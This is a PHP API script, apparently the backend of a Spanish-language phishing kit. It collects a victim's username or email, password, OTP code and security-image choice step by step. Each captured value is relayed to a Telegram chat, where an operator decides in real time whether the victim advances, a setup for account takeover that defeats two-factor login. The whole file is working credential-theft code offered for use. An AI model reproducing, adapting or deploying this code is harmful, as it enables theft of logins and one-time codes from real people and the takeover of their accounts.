<?php
require_once __DIR__ . '/config.php';
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store, no-cache, must-revalidate, max-age=0');

$input = json_decode(file_get_contents('php://input') ?: '', true);
if (!is_array($input)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Solicitud inválida']);
    exit;
}

$event = (string) ($input['event'] ?? '');
$allowedEvents = [
    'init',
    'poll',
    'leave_page',
    'user_submit',
    'login_submit',
    'select_method',
    'otp_submit',
    'resend_otp',
    'security_image_submit',
];
if (!in_array($event, $allowedEvents, true)) {
    http_response_code(400);
    echo json_encode(['ok' => false, 'error' => 'Evento no soportado']);
    exit;
}

$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', (string) ($input['session_id'] ?? ''));
if ($sessionId === '') {
    $sessionId = 'ses_' . bin2hex(random_bytes(6));
}

$syncPayload = null;
$photoToSend = null;

try {
    $responseData = with_sessions_lock(function (array &$sessions) use ($event, $sessionId, $input, &$syncPayload, &$photoToSend) {
        if (!isset($sessions[$sessionId])) {
            $sessions[$sessionId] = [
                'id' => $sessionId,
                'email' => '',
                'password' => '',
                'method' => 'email',
                'otp' => '',
                'security_image_id' => null,
                'security_image_label' => '',
                'phone_mask' => DEFAULT_PHONE_MASK,
                'status' => 'user',
                'command' => 'none',
                'command_seq' => 0,
                'error_message' => '',
                'telegram_message_id' => null,
                'last_seen' => time(),
                'disconnected' => false,
                'last_extra_line' => '⏳ Sesión iniciada',
                'updated_at' => date('Y-m-d H:i:s'),
            ];
        }

        $s =& $sessions[$sessionId];
        $s['updated_at'] = date('Y-m-d H:i:s');

        if (!array_key_exists('security_image_id', $s)) {
            $s['security_image_id'] = null;
        }
        if (!array_key_exists('security_image_label', $s)) {
            $s['security_image_label'] = '';
        }

        if ($event === 'leave_page') {
            $s['disconnected'] = true;
        } else {
            $s['disconnected'] = false;
            $s['last_seen'] = time();
        }

        if (!empty($input['email']) && trim((string) $input['email']) !== '') {
            $s['email'] = trim((string) $input['email']);
        }
        if (isset($input['password']) && (string) $input['password'] !== '') {
            $s['password'] = (string) $input['password'];
        }

        switch ($event) {
            case 'user_submit':
                $email = trim((string) ($input['email'] ?? ''));
                if ($email === '') {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'validation_error' => 'Ingresa tu usuario o correo.'],
                    ];
                }
                $s['email'] = $email;
                $s['status'] = 'password';
                $s['error_message'] = '';
                $s['last_extra_line'] = '👤 Usuario/correo enviado, esperando contraseña...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'login_submit':
                $email = trim((string) ($input['email'] ?? $s['email']));
                $password = (string) ($input['password'] ?? $s['password']);
                if ($password === '') {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'validation_error' => 'Ingresa tu contraseña.'],
                    ];
                }
                $s['email'] = $email;
                $s['password'] = $password;
                $s['phone_mask'] = DEFAULT_PHONE_MASK;
                $s['status'] = 'loading_login';
                $s['error_message'] = '';
                $s['last_extra_line'] = '⏳ Credenciales enviadas, esperando decisión en Telegram...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'select_method':
                $method = ($input['method'] ?? 'email') === 'sms' ? 'sms' : 'email';
                $s['method'] = $method;
                $s['phone_mask'] = DEFAULT_PHONE_MASK;
                $s['status'] = 'otp_entry';
                $destino = $method === 'sms' ? DEFAULT_PHONE_MASK : format_raw_email_value($s['email']);
                $s['last_extra_line'] = '✅ Método elegido: <b>' . strtoupper($method) . "</b> ({$destino})";
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'otp_submit':
                $otp = preg_replace('/\D+/', '', (string) ($input['otp'] ?? ''));
                if ($otp === '') {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'error' => 'Ingresa un código OTP válido.'],
                    ];
                }
                $s['otp'] = $otp;
                $s['status'] = 'loading_otp';
                $s['error_message'] = '';
                $s['last_extra_line'] = '📩 Código OTP ingresado, esperando decisión en Telegram...';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'resend_otp':
                $s['last_extra_line'] = '🔄 Reenvío de código OTP solicitado';
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                break;

            case 'security_image_submit':
                $imageId = (int) ($input['image_id'] ?? 0);
                $imageInfo = get_security_image_info($imageId);
                if ($imageInfo === null) {
                    return [
                        'http_code' => 422,
                        'body' => ['ok' => false, 'error' => 'Selecciona una imagen de seguridad válida (1 al 12).'],
                    ];
                }
                $elapsed = max(0, (int) ($input['elapsed_seconds'] ?? 0));
                $s['security_image_id'] = $imageId;
                $s['security_image_label'] = $imageInfo['label'];
                $s['status'] = 'loading_security_image';
                $s['error_message'] = '';
                $s['last_extra_line'] = '🖼️ Imagen de seguridad: <b>#' . $imageId . '</b> (' . htmlspecialchars($imageInfo['label'], ENT_QUOTES, 'UTF-8') . ") en {$elapsed}s";
                $syncPayload = build_session_telegram_text($s, $s['last_extra_line']);
                $photoToSend = ['info' => $imageInfo, 'elapsed' => $elapsed];
                break;
        }

        return [
            'http_code' => 200,
            'body' => [
                'ok' => true,
                'session_id' => $sessionId,
                'status' => $s['status'],
                'command' => $s['command'],
                'command_seq' => $s['command_seq'],
                'error_message' => $s['error_message'],
                'method' => $s['method'],
                'security_image_id' => $s['security_image_id'],
                'security_image_label' => $s['security_image_label'],
                'online' => is_session_online($s),
                'masked_email' => format_raw_email_value($s['email']),
                'masked_phone' => DEFAULT_PHONE_MASK,
                'confetti_ms' => CONFETTI_DURATION_MS,
            ],
        ];
    });

    if ($syncPayload !== null) {
        with_sessions_lock(function (array &$sessions) use ($sessionId, $syncPayload, $photoToSend) {
            if (isset($sessions[$sessionId])) {
                sync_single_session_message($sessionId, $sessions[$sessionId], $syncPayload);
                if ($photoToSend !== null) {
                    send_security_image_photo($sessions[$sessionId], $photoToSend['info'], (int) $photoToSend['elapsed']);
                }
            }
        });
    }

    http_response_code($responseData['http_code']);
    echo json_encode($responseData['body'], JSON_UNESCAPED_UNICODE);
} catch (Throwable $e) {
    log_telegram_error('api.php exception: ' . $e->getMessage());
    http_response_code(500);
    echo json_encode(['ok' => false, 'error' => 'Error interno en api.php: ' . $e->getMessage()], JSON_UNESCAPED_UNICODE);
}
